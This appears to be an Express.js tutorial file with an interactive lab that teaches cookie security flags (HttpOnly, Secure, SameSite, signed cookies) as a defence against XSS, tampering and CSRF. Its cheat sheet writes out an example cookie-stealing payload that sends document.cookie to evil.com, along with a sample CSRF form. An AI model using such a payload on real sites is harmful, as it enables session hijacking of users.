// =============================================================================
// 🍪 STEP 23: HTTP Cookies & Security Flags Deep Dive
// =============================================================================
// 💡 PREFER A STEP-BY-STEP BREAKDOWN WITH DEDICATED FRONTENDS?
// Check out the dedicated '02_cookies/' folder for 5 progressive runnable levels:
//   Level 1: 05_authentication/02_cookies/01_cookie_basics_lifecycle.js        (Port 7001) -> npm run cookie:1
//   Level 2: 05_authentication/02_cookies/02_cookie_security_httponly_secure.js (Port 7002) -> npm run cookie:2
//   Level 3: 05_authentication/02_cookies/03_signed_cookies_tampering.js        (Port 7003) -> npm run cookie:3
//   Level 4: 05_authentication/02_cookies/04_samesite_csrf_defense.js           (Port 7004) -> npm run cookie:4
//   Level 5: 05_authentication/02_cookies/05_cookie_preferences_cart_system.js   (Port 7005) -> npm run cookie:5
// Guide:     05_authentication/02_cookies/README.md
// =============================================================================
//
// 🧠 WHAT ARE COOKIES?
// -----------------------------------------------------------------------------
// HTTP is a STATELESS protocol. That means request #2 has NO idea who sent
// request #1! Every request is an isolated event.
//
// Cookies solve this by acting like a "visitor badge" pinned to the client's chest:
//   1. The SERVER issues a badge: Sends `Set-Cookie: name=value` header in response.
//   2. The BROWSER saves the badge in its local cookie jar.
//   3. On EVERY subsequent request to that domain, the browser AUTOMATICALLY includes:
//      `Cookie: name=value` in the request headers!
//
// 🛡️ CRITICAL COOKIE SECURITY ATTRIBUTES:
// -----------------------------------------------------------------------------
// 1. `httpOnly: true`
//    - The cookie CANNOT be accessed by JavaScript (`document.cookie` is blocked).
//    - ⚠️ SHIELDS AGAINST XSS (Cross-Site Scripting): Even if an attacker injects
//      malicious JS into your page, they CANNOT steal your auth cookie!
//
// 2. `secure: true`
//    - The browser will ONLY send the cookie over HTTPS (encrypted) connections.
//    - Prevents Man-in-the-Middle (MITM) packet sniffers on public Wi-Fi.
//    - (Note: In local development on http://localhost, set secure: false or test conditionally)
//
// 3. `sameSite: 'Strict' | 'Lax' | 'None'`
//    - Protects against CSRF (Cross-Site Request Forgery).
//    - 'Strict': Cookie is NEVER sent on cross-site requests (e.g., following an external link).
//    - 'Lax': Cookie sent on safe top-level navigations (clicking a regular link), but NOT on cross-origin POSTs.
//    - 'None': Cookie sent everywhere (requires `secure: true`).
//
// 4. `signed: true` (Cookie Tampering Prevention)
//    - Express signs the cookie using HMAC-SHA256 with a server-side secret key.
//    - Output format: `s:value.signature`
//    - If an attacker edits `role=user` to `role=admin` in their browser dev tools,
//      the signature will fail verification, and Express flags it as tampered!
//
// 5. Lifespan: Session Cookie vs Persistent Cookie
//    - No `maxAge` or `expires` = Session cookie (destroyed when browser closes).
//    - `maxAge: 1000 * 60 * 60 * 24` = Persistent cookie (survives browser restart for 24h).
// =============================================================================

const express = require('express');
const cookieParser = require('cookie-parser');

const app = express();
const PORT = process.env.PORT || 3000;

// Secret key used to sign and verify signed cookies
const COOKIE_SECRET = process.env.COOKIE_SECRET || 'super-secret-cryptographic-cookie-key-321!';

// Middleware to parse cookies
// Passing COOKIE_SECRET enables req.signedCookies!
app.use(cookieParser(COOKIE_SECRET));
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// -----------------------------------------------------------------------------
// 1. API Endpoints for Cookies
// -----------------------------------------------------------------------------

/**
 * 1. Set Regular / Client-Readable Cookie
 * Good for non-sensitive UI settings (Theme, UI language, Dismissed banner)
 */
app.post('/api/cookies/set-preference', (req, res) => {
  const { theme = 'dark', language = 'en' } = req.body;

  // Set regular cookie (accessible by document.cookie in JS)
  res.cookie('user_theme', theme, {
    maxAge: 7 * 24 * 60 * 60 * 1000, // 7 days in milliseconds
    sameSite: 'lax',
    httpOnly: false // Allowed in JS so frontend can read it instantly
  });

  res.cookie('user_lang', language, {
    maxAge: 7 * 24 * 60 * 60 * 1000,
    sameSite: 'lax',
    httpOnly: false
  });

  res.json({
    success: true,
    message: 'Preference cookies set successfully!',
    cookiesSet: { user_theme: theme, user_lang: language },
    type: 'Regular (Client Accessible)',
    notes: 'These can be read directly via JavaScript document.cookie for instantaneous UI updates.'
  });
});

/**
 * 2. Set Secure, HttpOnly, Signed Authentication Cookie
 * The gold standard for sensitive session tokens and identifiers!
 */
app.post('/api/cookies/set-secure-auth', (req, res) => {
  const { username = 'developer_shiva', role = 'member' } = req.body;

  const authData = JSON.stringify({
    uid: 'usr_98765',
    username,
    role
  });

  // Set signed, httpOnly cookie
  res.cookie('auth_token', authData, {
    httpOnly: true,              // 🛡️ Blocks document.cookie (XSS Defense)
    signed: true,                // 🛡️ HMAC-SHA256 signature (Tamper Proof)
    secure: false,               // Set to true in production (HTTPS)
    sameSite: 'strict',          // 🛡️ Blocks CSRF cross-origin submissions
    maxAge: 2 * 60 * 60 * 1000   // 2 hours
  });

  res.json({
    success: true,
    message: 'Secure signed cookie dispatched to browser!',
    cookieName: 'auth_token',
    securityAttributes: {
      httpOnly: true,
      signed: true,
      sameSite: 'strict',
      maxAge: '2 hours'
    },
    protection: 'JavaScript on the client page cannot read this cookie, and tampering will invalidate the HMAC signature.'
  });
});

/**
 * 3. Set In-Memory Session Cookie (Cleared on browser exit)
 */
app.post('/api/cookies/set-session-only', (req, res) => {
  // Without maxAge or expires, this cookie lives strictly in browser memory
  res.cookie('temporary_session_id', 'temp_' + Date.now(), {
    httpOnly: true,
    sameSite: 'lax'
    // Notice: NO maxAge and NO expires!
  });

  res.json({
    success: true,
    message: 'Session-only cookie set!',
    cookieName: 'temporary_session_id',
    behavior: 'Will be purged by the browser when the user closes their browser window.'
  });
});

/**
 * 4. Read Incoming Cookies (Demonstrates req.cookies vs req.signedCookies)
 */
app.get('/api/cookies/read', (req, res) => {
  // req.cookies contains ordinary, unsigned cookies
  const unsignedCookies = req.cookies;

  // req.signedCookies contains verified signed cookies.
  // If a signed cookie was tampered with, it will be placed in req.signedCookies with value false!
  const signedCookies = req.signedCookies;

  let authUser = null;
  if (signedCookies.auth_token) {
    try {
      authUser = JSON.parse(signedCookies.auth_token);
    } catch {
      authUser = signedCookies.auth_token;
    }
  }

  // Check raw header to inspect signature string
  const rawCookieHeader = req.headers.cookie || '(none)';

  res.json({
    success: true,
    receivedAt: new Date().toISOString(),
    rawCookieHeader,
    unsignedCookies,
    signedCookies,
    verifiedUser: authUser,
    isAuthValid: Boolean(signedCookies.auth_token),
    explanation: {
      reqCookies: 'Parsed plain cookies available to anyone.',
      reqSignedCookies: 'Parsed cookies whose cryptographic signature verified successfully.',
      tamperedWarning: signedCookies.auth_token === false ? '⚠️ ALERT: Cookie signature mismatch! Tampering detected!' : 'All signatures intact.'
    }
  });
});

/**
 * 5. Demonstrate Tampering: Attacker attempts to forge their role to "admin"
 */
app.get('/api/cookies/tamper-demo', (req, res) => {
  res.json({
    howTamperingFails: {
      step1: 'Server sends: s:{"role":"member"}.a89f... (value + HMAC signature)',
      step2: 'Attacker edits cookie in DevTools to: s:{"role":"admin"}.a89f...',
      step3: 'Server computes HMAC("role=admin", SECRET_KEY)',
      step4: 'Server sees computed signature does NOT match the signature in the cookie!',
      step5: 'Express cookie-parser rejects it and sets req.signedCookies["auth_token"] = false.'
    }
  });
});

/**
 * 6. Delete / Clear Cookies
 * NOTE: When clearing cookies, you MUST pass matching path and domain options!
 */
app.post('/api/cookies/clear', (req, res) => {
  const { cookieName } = req.body;

  if (cookieName) {
    res.clearCookie(cookieName);
  } else {
    // Clear all standard test cookies
    res.clearCookie('user_theme');
    res.clearCookie('user_lang');
    res.clearCookie('auth_token');
    res.clearCookie('temporary_session_id');
  }

  res.json({
    success: true,
    message: cookieName ? `Cookie '${cookieName}' cleared!` : 'All test cookies cleared via Set-Cookie Max-Age=0 header.'
  });
});

// -----------------------------------------------------------------------------
// 2. Interactive Web GUI
// -----------------------------------------------------------------------------
app.get('/', (req, res) => {
  res.send(`
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>🍪 HTTP Cookies & Security Flags Lab</title>
  <link rel="preconnect" href="https://fonts.googleapis.com">
  <link href="https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700&family=Fira+Code:wght@400;500&display=swap" rel="stylesheet">
  <style>
    :root {
      --bg: #0b1120;
      --card: #1e293b;
      --card-border: #334155;
      --accent: #0ea5e9;
      --accent-hover: #0284c7;
      --emerald: #10b981;
      --rose: #f43f5e;
      --amber: #f59e0b;
      --text: #f8fafc;
      --text-muted: #94a3b8;
    }
    * { box-sizing: border-box; margin: 0; padding: 0; }
    body {
      font-family: 'Inter', sans-serif;
      background: var(--bg);
      color: var(--text);
      padding: 30px 20px;
      line-height: 1.6;
    }
    .container { max-width: 1100px; margin: 0 auto; }
    header { text-align: center; margin-bottom: 30px; }
    h1 { font-size: 2.2rem; font-weight: 700; background: linear-gradient(135deg, #38bdf8, #818cf8); -webkit-background-clip: text; -webkit-text-fill-color: transparent; }
    p.subtitle { color: var(--text-muted); font-size: 1.05rem; margin-top: 8px; }

    .grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(320px, 1fr)); gap: 24px; margin-bottom: 30px; }
    .card {
      background: var(--card);
      border: 1px solid var(--card-border);
      border-radius: 14px;
      padding: 24px;
      box-shadow: 0 10px 25px -5px rgba(0,0,0,0.3);
    }
    .card h2 { font-size: 1.2rem; font-weight: 600; margin-bottom: 14px; display: flex; align-items: center; gap: 8px; }

    .form-group { margin-bottom: 14px; }
    label { display: block; font-size: 0.85rem; font-weight: 500; color: var(--text-muted); margin-bottom: 6px; }
    input, select {
      width: 100%;
      padding: 10px 14px;
      border-radius: 8px;
      border: 1px solid var(--card-border);
      background: #060b16;
      color: var(--text);
      font-size: 0.95rem;
      outline: none;
      transition: border-color 0.2s;
    }
    input:focus, select:focus { border-color: var(--accent); }

    button {
      width: 100%;
      padding: 11px 16px;
      border: none;
      border-radius: 8px;
      background: var(--accent);
      color: white;
      font-weight: 600;
      font-size: 0.9rem;
      cursor: pointer;
      transition: all 0.2s;
      display: flex;
      justify-content: center;
      align-items: center;
      gap: 6px;
    }
    button:hover { background: var(--accent-hover); transform: translateY(-1px); }
    button.danger { background: #e11d48; }
    button.danger:hover { background: #be123c; }
    button.secondary { background: #334155; }
    button.secondary:hover { background: #475569; }

    .result-box {
      margin-top: 14px;
      padding: 14px;
      background: #060b16;
      border: 1px solid var(--card-border);
      border-radius: 8px;
      font-family: 'Fira Code', monospace;
      font-size: 0.8rem;
      white-space: pre-wrap;
      word-break: break-all;
      max-height: 240px;
      overflow-y: auto;
      color: #38bdf8;
    }

    .flag-badge {
      display: inline-block;
      padding: 3px 8px;
      border-radius: 6px;
      font-size: 0.72rem;
      font-weight: 600;
      margin: 2px;
    }
    .flag-http { background: rgba(236, 72, 153, 0.2); color: #f472b6; border: 1px solid #ec4899; }
    .flag-sign { background: rgba(16, 185, 129, 0.2); color: #34d399; border: 1px solid #10b981; }
    .flag-same { background: rgba(245, 158, 11, 0.2); color: #fbbf24; border: 1px solid #f59e0b; }

    .diff-box {
      background: #090e1a;
      border-left: 4px solid var(--accent);
      padding: 14px;
      border-radius: 6px;
      font-size: 0.85rem;
      margin-top: 15px;
    }
  </style>
</head>
<body>
  <div class="container">
    <header>
      <h1>🍪 Express Cookies & Security Flags Lab</h1>
      <p class="subtitle">Understand HTTP cookies, HttpOnly defense against XSS, Signed Cookies against tampering, and SameSite policies.</p>
    </header>

    <div class="grid">
      <!-- 1. Regular Preference Cookie -->
      <div class="card">
        <h2><span>🎨</span> 1. Regular Unsigned Cookie</h2>
        <p style="font-size: 0.85rem; color: var(--text-muted); margin-bottom: 12px;">
          Readable directly by JavaScript. Great for UI preferences like theme or language.
        </p>
        <div class="form-group">
          <label>Theme Preference</label>
          <select id="prefTheme">
            <option value="midnight-blue">Midnight Blue</option>
            <option value="cyberpunk-neon">Cyberpunk Neon</option>
            <option value="emerald-matrix">Emerald Matrix</option>
          </select>
        </div>
        <div class="form-group">
          <label>Language</label>
          <select id="prefLang">
            <option value="en">English (en)</option>
            <option value="es">Spanish (es)</option>
            <option value="hi">Hindi (hi)</option>
          </select>
        </div>
        <button onclick="setPreferences()">💾 Set Regular Cookie</button>
        <div id="prefResult" class="result-box">Waiting for action...</div>
      </div>

      <!-- 2. Secure HttpOnly & Signed Auth Cookie -->
      <div class="card">
        <h2><span>🛡️</span> 2. HttpOnly & Signed Cookie</h2>
        <p style="font-size: 0.85rem; color: var(--text-muted); margin-bottom: 12px;">
          Protected by <span class="flag-badge flag-http">HttpOnly</span> (invisible to JS) and <span class="flag-badge flag-sign">Signed</span> (HMAC verified).
        </p>
        <div class="form-group">
          <label>Username</label>
          <input type="text" id="authUsername" value="alex_sec">
        </div>
        <div class="form-group">
          <label>Role</label>
          <select id="authRole">
            <option value="member">Member</option>
            <option value="admin">Administrator</option>
            <option value="auditor">Security Auditor</option>
          </select>
        </div>
        <button onclick="setSecureAuth()">🔐 Issue Secure Cookie</button>
        <div id="authResult" class="result-box">Waiting for action...</div>
      </div>

      <!-- 3. Active Cookie Inspector -->
      <div class="card">
        <h2><span>🔍</span> 3. Inspect Incoming Cookies</h2>
        <p style="font-size: 0.85rem; color: var(--text-muted); margin-bottom: 12px;">
          Sends a request to the server and inspects what cookies the browser sent along in the HTTP header.
        </p>
        <div style="display: flex; gap: 8px; margin-bottom: 10px;">
          <button onclick="readCookies()">📥 Read Server Cookies</button>
          <button class="danger" onclick="clearAllCookies()">🧹 Clear Cookies</button>
        </div>
        <div id="readResult" class="result-box">Click 'Read Server Cookies'...</div>
      </div>
    </div>

    <!-- Live Client JS vs Server Cookie Comparison -->
    <div class="card" style="margin-bottom: 30px;">
      <h2><span>⚖️</span> 4. Client-Side (document.cookie) vs Server-Side Verification</h2>
      <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 20px;">
        <div>
          <h3 style="font-size: 0.95rem; color: #38bdf8; margin-bottom: 8px;">What Client JavaScript can see (document.cookie):</h3>
          <div id="clientJsCookies" class="result-box" style="height: 120px;">Checking document.cookie...</div>
          <p style="font-size: 0.78rem; color: var(--text-muted); margin-top: 6px;">
            Notice: The secure <code>auth_token</code> cookie will NEVER appear here because <strong>HttpOnly</strong> strictly blocks JavaScript!
          </p>
        </div>
        <div>
          <h3 style="font-size: 0.95rem; color: #10b981; margin-bottom: 8px;">What the Server receives (req.cookies & req.signedCookies):</h3>
          <div id="serverParsedCookies" class="result-box" style="height: 120px;">Click 'Read Server Cookies' above.</div>
          <p style="font-size: 0.78rem; color: var(--text-muted); margin-top: 6px;">
            The server automatically verifies HMAC signature and separates signed cookies from unsigned ones!
          </p>
        </div>
      </div>
    </div>

    <!-- Security Deep Dive Accordion -->
    <div class="card">
      <h2><span>📚</span> 5. Cookie Security Cheat Sheet</h2>
      <div class="diff-box">
        <strong>1. Why use HttpOnly?</strong>
        <p style="color: var(--text-muted);">If a hacker finds an XSS vulnerability (e.g. injecting a script into a comment box), they can execute <code>fetch('evil.com?c=' + document.cookie)</code>. With <code>httpOnly: true</code>, the browser returns an empty string for that cookie, preventing session hijacking completely!</p>
      </div>
      <div class="diff-box">
        <strong>2. Why use Signed Cookies?</strong>
        <p style="color: var(--text-muted);">If you store <code>role=user</code> in an unsigned cookie, any user can open Chrome DevTools, edit it to <code>role=admin</code>, and refresh. With signed cookies, Express attaches an HMAC signature based on a server secret. If even 1 character changes, the signature verification fails instantly!</p>
      </div>
      <div class="diff-box">
        <strong>3. What does SameSite=Strict / Lax do?</strong>
        <p style="color: var(--text-muted);">CSRF happens when an attacker creates a malicious page with a form that submits to your bank: <code>&lt;form action="bank.com/transfer" method="POST"&gt;</code>. With <code>SameSite: 'Lax'</code> or <code>'Strict'</code>, the browser refuses to send the cookie along with cross-site requests.</p>
      </div>
    </div>
  </div>

  <script>
    function updateClientCookieDisplay() {
      const clientBox = document.getElementById('clientJsCookies');
      const raw = document.cookie;
      if (!raw) {
        clientBox.innerHTML = '(Empty - No non-HttpOnly cookies found in document.cookie)';
      } else {
        clientBox.innerHTML = raw.split('; ').map(c => '• ' + c).join('\\n');
      }
    }

    async function setPreferences() {
      const theme = document.getElementById('prefTheme').value;
      const language = document.getElementById('prefLang').value;
      const res = await fetch('/api/cookies/set-preference', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ theme, language })
      });
      const data = await res.json();
      document.getElementById('prefResult').innerHTML = JSON.stringify(data, null, 2);
      updateClientCookieDisplay();
    }

    async function setSecureAuth() {
      const username = document.getElementById('authUsername').value;
      const role = document.getElementById('authRole').value;
      const res = await fetch('/api/cookies/set-secure-auth', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username, role })
      });
      const data = await res.json();
      document.getElementById('authResult').innerHTML = JSON.stringify(data, null, 2);
      updateClientCookieDisplay();
    }

    async function readCookies() {
      const res = await fetch('/api/cookies/read');
      const data = await res.json();
      document.getElementById('readResult').innerHTML = JSON.stringify(data, null, 2);
      document.getElementById('serverParsedCookies').innerHTML = 
        'Signed Cookies: ' + JSON.stringify(data.signedCookies, null, 2) + '\\n\\n' +
        'Unsigned Cookies: ' + JSON.stringify(data.unsignedCookies, null, 2);
      updateClientCookieDisplay();
    }

    async function clearAllCookies() {
      const res = await fetch('/api/cookies/clear', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({}) });
      const data = await res.json();
      document.getElementById('readResult').innerHTML = JSON.stringify(data, null, 2);
      document.getElementById('serverParsedCookies').innerHTML = '(Cleared)';
      updateClientCookieDisplay();
    }

    // Initialize display on load
    updateClientCookieDisplay();
  </script>
</body>
</html>
  `);
});

// -----------------------------------------------------------------------------
// 3. Start Server
// -----------------------------------------------------------------------------
if (require.main === module) {
  app.listen(PORT, () => {
    console.log(`\n=============================================================`);
    console.log(`🍪 Step 23: Cookies & Security Flags Server`);
    console.log(`📡 Server running at: http://localhost:${PORT}`);
    console.log(`📖 Open in browser to test HttpOnly, Signed Cookies & Tampering`);
    console.log(`=============================================================\n`);
  });
}

module.exports = { app };
